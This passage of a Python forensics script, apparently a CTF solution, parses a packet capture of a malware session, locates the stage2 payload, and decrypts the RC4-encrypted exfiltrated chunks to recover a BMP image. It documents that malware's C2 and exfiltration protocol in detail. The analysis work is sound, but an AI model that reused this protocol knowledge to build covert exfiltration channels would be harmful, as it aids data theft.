        if direction == 's2c' and len(payload) == 4:
            stage2_size = struct.unpack('<I', payload)[0]
            size_idx = idx
            break
    if size_idx is None:
        raise RuntimeError('Khong tim thay 4 byte stage2 size sau banner.')

    remain = stage2_size
    idx = size_idx + 1
    while idx < len(conv) and remain > 0:
        direction, payload, pktno = conv[idx]
        if direction == 's2c':
            remain -= min(remain, len(payload))
        idx += 1
    if remain != 0:
        raise RuntimeError('Khong du stage2 blob tu server.')
    return banner_idx, size_idx, stage2_size, idx


def decrypt_exfil(conv, start_idx):
    idx = start_idx
    if idx < len(conv) and conv[idx][0] == 'c2s' and len(conv[idx][1]) == 4:
        kickoff = conv[idx][1]
        print(f'[+] Kickoff 4-byte packet found at conv[{idx}] pkt#{conv[idx][2]}')
        print(f'    raw = {kickoff.hex()}')
        idx += 1

    commands = []
    chunks = []
    while idx < len(conv):
        direction, payload, pktno = conv[idx]
        if direction != 's2c' or len(payload) != 1:
            idx += 1
            continue
        cmd = payload[0]
        if cmd not in (0, 1, 2, 3):
            print(f'[!] Invalid command at conv[{idx}] pkt#{pktno}: {cmd:02x}')
            idx += 1
            continue
        key = GEN[cmd](SESSION_KEY)
        commands.append(cmd)
        print(f'[+] Command #{len(commands):02d}: {cmd} at conv[{idx}] pkt#{pktno}')
        idx += 1
        if idx >= len(conv):
            print('[!] End of conversation after command.')
            break
        if conv[idx][0] != 'c2s' or len(conv[idx][1]) != 4:
            print(f'[!] Missing 4-byte packet after command #{len(commands)} at conv[{idx}]')
            break
        enc_len = conv[idx][1]
        dec_len = rc4_crypt(enc_len, key)
        chunk_len = struct.unpack('<I', dec_len)[0]
        print(f'    enc_len={enc_len.hex()}  dec_len={chunk_len}')
        idx += 1
        enc_chunk = bytearray()
        while idx < len(conv):
            d2, p2, pkt2 = conv[idx]
            if d2 == 's2c' and len(p2) == 1 and p2[0] in (0, 1, 2, 3):
                break
            if d2 == 'c2s':
                enc_chunk.extend(p2)
            idx += 1
        if len(enc_chunk) < chunk_len:
            print(f'[!] Chunk data too short: have={len(enc_chunk)} need={chunk_len}')
            break
        chunks.append(rc4_crypt(bytes(enc_chunk[:chunk_len]), key))
        print(f'    collected={len(enc_chunk)} bytes, used={chunk_len} bytes')
    return commands, b''.join(chunks)


def main():
    if not PCAPNG_FILE.is_file():
        raise SystemExit(f'[!] File not found: {PCAPNG_FILE}')
    print(f'[+] Input: {PCAPNG_FILE}')
    conv = collect_conversation_packets(PCAPNG_FILE)
    print(f'[+] Conversation payload packets: {len(conv)}')
    banner_idx, size_idx, stage2_size, after_stage2 = find_stage2_end(conv)
    print(f'[+] Banner idx      : {banner_idx}')
    print(f'[+] Stage2 size idx : {size_idx}')
    print(f'[+] Stage2 size     : {stage2_size}')
    print(f'[+] After stage2 idx: {after_stage2}')
    commands, bmp = decrypt_exfil(conv, after_stage2)
    print(f'[+] Commands found  : {len(commands)}')
    print('[+] Commands hex    : ' + ' '.join(f'{x:02x}' for x in commands))
    print(f'[+] Recovered bytes : {len(bmp)}')
    print(f'[+] Header          : {bmp[:16].hex()}')
    if bmp[:2] == b'BM':
        OUT_BMP.write_bytes(bmp)
        print(f'[+] Saved BMP -> {OUT_BMP}')
    else:
        OUT_BIN.write_bytes(bmp)
        print(f'[!] Output does not start with BM; saved -> {OUT_BIN}')


if __name__ == '__main__':
    main()
```